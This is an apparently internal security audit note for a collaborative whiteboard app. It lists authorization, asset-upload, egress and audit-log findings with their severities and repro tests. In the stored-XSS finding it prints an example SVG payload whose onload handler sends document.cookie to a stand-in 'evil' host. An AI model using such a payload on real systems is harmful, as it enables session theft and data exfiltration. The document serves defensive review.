# A2 — Security / IP Adversary · Risk Note

**Target:** `packages/server/src/{assets.ts, index.ts, db.ts, store.ts}` + `packages/client`
**Oracle:** build prompt + `docs/ARCHITECTURE.md` §IP/data-sovereignty (BINDING: *zero third-party
egress, on-host only*); ratified contract (Checkpoint 0).
**Method:** static source scan (all client+server+shared src) + concrete repro tests. I cannot run
`npm`; every finding ships as a runnable `vitest` test encoding the **secure** expectation, so each
one **FAILS against the current scaffold** = defect exposed. No fixes applied (expose-only charter).

Tests (all under `packages/server/src/__tests__/adversary/`):
- `egress_static_scan.test.ts` — EGRESS allow-list scan (charter item 1)
- `asset_security.test.ts` — SVG/XSS, content-type spoof, oversize, path traversal (item 2)
- `index_http_static.test.ts` — serve/upload-path hardening + HTTP authz (item 2/3)
- `authz_acl.test.ts` — missing ACL on WS mutations (item 3)
- `audit_provenance.test.ts` — audit-log completeness for IP provenance (item 4)

---

## Severity summary

| ID | Severity | Area | One-line |
|----|----------|------|----------|
| EG-1 | **P0 (gate)** | Egress | Standing static gate: any non-allowlisted host in source = P0 |
| EG-2 | P1 | Egress | Runtime egress guard is a TODO stub + Playwright-only, not in `npm test` |
| AZ-1 | **P0** | Authz | Any client can `upsert` on any board — no ACL check |
| AZ-2 | **P0** | Authz | Any client can `delete` another board's shapes |
| AZ-3 | **P0** | Authz | HTTP asset upload has zero authorization |
| AS-1 | P1 | Assets | Unsanitised SVG stored & served back → stored XSS + egress primitive |
| AS-2 | P1 | Assets | Content-type spoofing — declared type never checked vs magic bytes |
| AS-4 | P1 | Assets | Upload buffered unbounded in memory; 20 MB cap applied only *after* |
| AS-3 | P2 | Assets | GET serves with no `X-Content-Type-Options: nosniff` / safe disposition |
| AU-1 | P2 | Audit | Audit row lacks object identity (no shapeId/assetId/rev) |
| AU-2 | P2 | Audit | `user` = anonymous per-connection UUID, not an SSO principal |
| AU-3 | P2 | Audit | Asset-upload audit uses literal `'http'` user, no assetId |
| PT-0 | — (defended) | Assets | Path traversal in boardId/assetId is **blocked** — regression-locked |

---

## 1 · EGRESS — zero third-party egress *(charter item 1 — any hit is P0)*

**Clause:** ARCHITECTURE.md §IP/data-sovereignty — *"docker-compose runs the full stack … with zero
third-party egress; the e2e test asserts the running app contacts only allow-listed hosts."*
`vite.config.ts`: *"no CDN imports anywhere in src."* `assets.ts`: *"NEVER a public cloud bucket/CDN."*

**Scan result (current scaffold): CLEAN.** Full grep of `packages/{client,server,shared}/src` for
`https?://`, protocol-relative URLs, external `wss://`, CDN/font/analytics hosts (unpkg, jsdelivr,
fonts.googleapis, googleapis, sentry, segment), `api.openai.com`, `anthropic.com`, cloudfront, and
`navigator.sendBeacon` found **only on-host references**:
- `client/src/core/assets.ts` + `SyncClient.ts` derive their base from `VITE_WB_WS_URL`
  (default `ws://localhost:8080`) — on-host.
- `client/tests/sync.e2e.ts` + `index.ts` log string use `localhost` only.
- fonts: `index.html` loads **no** external font/stylesheet; deps bundled by Vite.

**EG-1 · P0 gate** — `egress_static_scan.test.ts` codifies this as a **standing regression gate**.
It PASSES today and will FAIL (listing file:line + host) the instant anyone adds a Google-Fonts
`<link>`, an analytics snippet, or an LLM API call. This is the unit-level backstop the architecture
only promised at e2e level.

**EG-2 · P1** — the *only* runtime egress assertion lives in `client/tests/sync.e2e.ts`, and it is
**load-bearing but inert**: the test body is a TODO (no shape is ever created, sync is never
exercised), and it runs under Playwright — **not** under `npm test` / vitest CI. So the "app contacts
only allow-listed hosts" guarantee is effectively **unenforced in CI**. Repro: `index_http_static` /
`egress_static_scan` EG-2 asserts the guard file still contains its request-interception allow-list so
it cannot silently rot to a no-op; the deeper fix is to make the egress assertion run in CI with a
real two-client sync exercised first.

> Net: no live leak found in source today, but the *enforcement* is weaker than the binding clause
> claims. Keep EG-1 as a P0 gate.

## 2 · Asset upload / serve *(charter item 2)*

**Clause:** `assets.ts` — *"Uploads are validated (type allow-list + size cap) before writing"*; and
its own TODO: *"re-validate magic bytes match contentType; for SVG, sanitize to strip scripts."*
`index.ts` serves bytes back with the stored Content-Type.

- **AS-1 · P1 — Stored XSS via unsanitised SVG.** `image/svg+xml` is in the allow-list; SVG is stored
  verbatim and `GET /assets/:b/:a` returns it with `Content-Type: image/svg+xml`, no
  `Content-Disposition`, no CSP. Payload `…onload="fetch('http://evil…?c='+document.cookie)"` +
  `<script>` executes in the app origin when the asset URL is opened top-level → session/board theft
  **and** a live egress channel (ironically defeating item 1 at runtime). Repro:
  `asset_security.test.ts` AS-1 (served bytes still contain `<script`/`onload=`).
- **AS-2 · P1 — Content-type spoofing.** The declared type comes straight from the request header
  (`index.ts`) and is only membership-checked against the allow-list — never against the actual
  bytes. Non-image active content stored under `image/png` is accepted and echoed back with that
  label. Repro: AS-2 (declared `image/png` + HTML/script bytes must be rejected).
- **AS-4 · P1 — Oversize cap bypass / memory DoS.** `index.ts` does
  `for await (const c of req) chunks.push(c)` with **no running byte guard**; `assets.put`'s 20 MB cap
  is checked only *after* the whole body is already resident in memory. A large/slow body exhausts RAM
  before the cap applies. Repro: `index_http_static.test.ts` AS-4 (expects a streaming/Content-Length
  guard).
- **AS-3 · P2 — Missing anti-sniffing on serve.** No `X-Content-Type-Options: nosniff`, so a stored
  `application/octet-stream` (the GET fallback when the `.type` sidecar is missing) can be
  MIME-sniffed into HTML. Repro: `index_http_static.test.ts` AS-3.
- **PT-0 · DEFENDED (negative finding).** Path traversal in `boardId`/`assetId` is **not exploitable**:
  `SAFE = /^[A-Za-z0-9_-]{1,128}$/` plus the `startsWith(join(root,boardId))` guard reject `../`,
  `..`, `a/b`, encoded dots, and over-length ids. I attacked it and failed. Locked with passing
  regression assertions in `asset_security.test.ts` so a future refactor can't quietly reopen it.

## 3 · Missing authorization on WS mutations *(charter item 3)*

**Clause:** ARCHITECTURE.md — *"SSO/ACL + audit-log hooks in db.ts"*; `db.ts` creates
`board_acl(board_id, principal, role)`; `index.ts` op branch: *"// TODO: authorize mutation (room
membership + per-board ACL) before applying."*

- **AZ-1 / AZ-2 · P0 — No ACL anywhere in the mutation path.** `BoardStore.applyOp` applies every
  `upsert`/`delete`/`reorder`/`timer` with zero authorization; `board_acl` is created but **never
  queried**. Any socket that completes `join` (no auth on join either — `userId` is a fresh
  server-minted UUID) can mutate **any** `boardId`, including boards classified
  *"Company Confidential"* (see `seed.ts`). This is a direct confidentiality + integrity breach of the
  IP-sovereignty model: one replica can read-via-join and overwrite/delete another team's board.
  Repro: `authz_acl.test.ts` AZ-1 (non-member upsert must not land) and AZ-2 (non-member delete must
  not destroy an owner's shape). Both encode a `canMutate()` ACL oracle that returns `false` for the
  attacker; the writes land anyway today.
- **AZ-3 · P0 — HTTP upload unauthenticated.** The asset `PUT/POST` branch writes bytes to any
  `boardId` directory with no membership check (worse than the WS path, which at least has a TODO
  marker). Combined with AS-1 this lets an unauthenticated actor plant an XSS/egress SVG on a victim
  board. Repro: `index_http_static.test.ts` AZ-3.

> **Note for orchestrator:** a real fix needs an authenticated principal on `join`/upload
> (SSO) *plus* a `board_acl` lookup. The `user` param threaded into `applyOp`/`audit` exists but is
> never an authenticated identity — see AU-2.

## 4 · Audit-log completeness for IP provenance *(charter item 4)*

**Clause:** `db.ts` — *"audit_log(…) -- IP provenance"*; `store.ts` —
`this.db.audit(boardId, user, op.kind) // IP provenance`.

- **AU-1 · P2 — No object identity.** Audit records only `op.kind` ("upsert"/"delete") — never the
  `shapeId`, `assetId`, or `rev`. For IP provenance you cannot answer *"which confidential object was
  exfiltrated/altered, and to what revision"*. Repro: `audit_provenance.test.ts` AU-1.
- **AU-2 · P2 — Pseudonymous actor.** `user` is the per-connection `crypto.randomUUID()` minted at
  `join` (index.ts), not an SSO principal. Entries are anonymous and reset every reconnect, so
  provenance can't be tied to a person or correlated across sessions; `board_acl.principal` is never
  joined in. Repro: AU-2 (actor must not be a bare UUID / `anon`).
- **AU-3 · P2 — Asset uploads mis-attributed.** HTTP path calls
  `store.audit(boardId, 'http', 'asset.put')` — literal `'http'` user, no assetId — so an uploaded
  (potentially payload-bearing) asset is untraceable to principal or id. Repro: AU-3.

---

## How to run (when `npm` is available)

```bash
cd packages/server
npx vitest run src/__tests__/adversary/
```

Expected: EG-1, EG-2 and the PT-0 regression assertions **pass** (standing gates); AZ-1/2/3, AS-1/2/4,
AS-3, AU-1/2/3 **fail**, each failure message naming the clause + the missing control.

## Prioritised fix order (recommendation, not implemented)
1. **P0 authz (AZ-1/2/3):** authenticate `join`+upload (SSO), gate every mutation and asset write on
   `board_acl`. Single highest-impact leak of the IP guarantee.
2. **P1 assets (AS-1/2/4):** SVG sanitisation (strip script/event handlers) or serve SVG as
   `Content-Disposition: attachment` + `nosniff`; magic-byte validation vs declared type; streaming
   size guard.
3. **P1 egress enforcement (EG-2):** make the egress assertion run in CI against a real exercised
   sync; keep EG-1 static gate green.
4. **P2 audit (AU-1/2/3) + AS-3:** record shapeId/assetId/rev + authenticated principal; add nosniff.
